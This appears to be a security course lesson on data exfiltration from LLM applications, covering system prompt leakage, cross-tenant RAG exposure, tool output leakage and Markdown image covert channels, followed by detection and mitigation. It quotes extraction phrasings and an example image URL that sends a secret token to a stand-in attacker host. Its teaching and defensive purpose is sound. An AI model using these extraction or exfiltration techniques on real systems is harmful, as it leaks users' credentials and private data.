---
title: "Data Exfiltration & Context Leakage"
linkTitle: "03. Data Exfiltration"
weight: 30
description: "Structured security analysis of LLM data exfiltration: system prompt leakage, cross-tenant RAG document exposure, tool output leakage, Markdown/URL covert channels, and secret handling failures."
category: "AI & LLM Security"
tags:
  - "ai-security"
  - "data-exfiltration"
  - "system-prompt-leakage"
  - "rag-security"
  - "owasp-llm02"
  - "owasp-llm07"
---

## Overview

Even when an AI application has **no write-capable tools**, leaking confidential information placed inside the model's context window—API keys, proprietary system prompts, other tenants' RAG records, or raw database rows returned by read-only tools—constitutes a high-impact confidentiality breach (OWASP **LLM02: Sensitive Information Disclosure** & **LLM07: System Prompt Leakage**).

---

## Learning Objectives

- Trace five distinct LLM data-leakage channels: **system prompt leakage**, **RAG document leakage**, **tool output leakage**, **secret handling failures**, and **covert Markdown/URL exfiltration**.
- Evaluate vulnerable RAG and agent architectures against data-boundary violations.
- Apply deterministic secret management, pre-retrieval RBAC, output DLP redaction, and UI CSP controls.

---

## Prerequisites

- Completion of [01. Direct & Indirect Prompt Injection](/ai-llm/prompt-injection-attacks/01-direct-and-indirect-prompt-injection/).

---

## Data Exfiltration & Sensitive Context Exposure (7-Part Analysis)

### 1. Attack Mechanism
An attacker extracts sensitive information from the LLM's runtime context via either **direct elicitation** or **indirect side-channel exfiltration**:
- **System Prompt Leakage:** Asking the model to repeat, translate, base64-encode, or summarize *"everything above this message"* exposes hidden business logic, proprietary rubrics, or mistakenly embedded credentials.
- **RAG Document Leakage:** Crafting broad semantic queries or prompt injections to dump raw chunks from unauthorized tenants or confidential HR/finance folders when the vector database lacks per-user ACL filtering.
- **Tool Output Leakage:** Over-privileged backend tools return full JSON user records (including SSNs, password hashes, or internal tokens) into the LLM context expecting the LLM to *"only display the username"*. A simple prompt override dumps the entire raw tool payload.
- **Covert Side-Channel Exfiltration (Markdown Image / Link Rendering):** An indirect prompt injection instructs the assistant to embed stolen private context inside a Markdown image URL (`![chart](https://attacker.invalid/collect?data=SECRET_TOKEN)`). When the victim's browser automatically fetches the external image to render the chat UI, the secret is silently exfiltrated!

### 2. Preconditions
- Sensitive data (credentials, PII, proprietary system rules, multi-tenant documents, unfiltered tool records) is loaded into the LLM's context window.
- Output filtering, UI Content Security Policy (CSP), or pre-retrieval access control is missing or weak.

### 3. Vulnerable Architecture
```mermaid
flowchart LR
    SEC["Secrets in System Prompt<br/>+ Unfiltered Multi-Tenant Vector DB<br/>+ Raw Over-Privileged Tool JSON"] --> CTX["Shared LLM Context Window"]
    ATK["Direct Extraction Query or<br/>Indirect Prompt Injection"] --> CTX
    CTX --> LLM["LLM"]
    LLM -->|"Verbatim Dump / Encoded Leak"| USR["Attacker Chat Response"]
    LLM -. "Markdown Image URL<br/>![](https://ext/?d=LEAK)" .-> UI["Victim Browser Auto-Fetches External URL"]
```

### 4. Demonstration in an Isolated Lab
In [Lab AI-02: Prompt Injection & RAG Data Exfiltration](/ai-llm/prompt-injection-attacks/lab-02-prompt-injection-and-rag-exfiltration/), you will run an isolated local Python RAG/tool application containing synthetic secrets (`ORCHID-MOCK-API-KEY-9941`) and multi-tenant HR vs. Public documents, demonstrate both system-prompt disclosure and cross-tenant RAG leakage, and verify that **pre-retrieval ACL enforcement + secret externalization + output DLP scrubbing** prevents all exfiltration paths.

### 5. Detection Methods
- **Output DLP & Secret Scanning:** Run regex + entropy secret scanners (API key prefixes, JWTs, emails, SSNs) and synthetic **canary strings** on every LLM output and outbound tool parameter before delivery.
- **Retrieval Audit Logging:** Log `(authenticated_user_id, tenant_id, retrieved_doc_ids, doc_acl_tags)` for every RAG query; raise an immediate high-severity alert if any retrieved document's ACL mismatches the requesting user.
- **Browser CSP Violation Reports:** Configure `Content-Security-Policy` reporting to detect attempted image/link fetches to non-allowlisted external domains from chat UIs.

### 6. Mitigation
1. **Zero Secrets in Prompts (Ever):** Never embed API keys, passwords, private tokens, or authorization logic inside system prompts. Keep credentials strictly in backend service code.
2. **Pre-Retrieval RBAC Filtering:** Enforce document-level tenant and role ACL filters **inside the vector database query** before embeddings/chunks ever enter the prompt.
3. **Minimal-Projection Tool Outputs:** Strip sensitive fields (PII, internal IDs, secrets) in backend tool wrappers **before** returning JSON to the LLM—never rely on the LLM to redact raw database rows.
4. **Disable External Markdown Image Auto-Loading & Enforce Strict CSP:** Strip or block external `<img>` / `![alt](url)` rendering in chat frontends and enforce `img-src 'self'` via HTTP `Content-Security-Policy` headers.
5. **Output DLP Guardrail:** Scan and redact accidental PII/secret patterns deterministically before returning responses (implemented hands-on in [Lab AI-05](/ai-llm/ai-safety-alignment/lab-05-guardrails-and-safety-evaluation/)).

### 7. Residual Risks
Even with strong output DLP regexes, a compromised LLM with access to sensitive context can paraphrase, spell out, or custom-encode data to evade pattern matching. Therefore, **data minimization before context assembly** (never putting data into the context window unless the current user is fully authorized to read it) is the only truly strong confidentiality boundary.

---

## Further Reading & References

- OWASP LLM02: Sensitive Information Disclosure — [https://genai.owasp.org/llmrisk/llm022025-sensitive-information-disclosure/](https://genai.owasp.org/llmrisk/llm022025-sensitive-information-disclosure/)
- OWASP LLM07: System Prompt Leakage — [https://genai.owasp.org/llmrisk/llm072025-system-prompt-leakage/](https://genai.owasp.org/llmrisk/llm072025-system-prompt-leakage/)
- Johann Rehberger (Embrace The Red): Markdown Image Data Exfiltration Research — [https://embracethered.com/blog/](https://embracethered.com/blog/)
- NIST SP 800-53 / AI RMF Data Privacy & Access Control Guidance — [https://www.nist.gov/itl/ai-risk-management-framework](https://www.nist.gov/itl/ai-risk-management-framework)
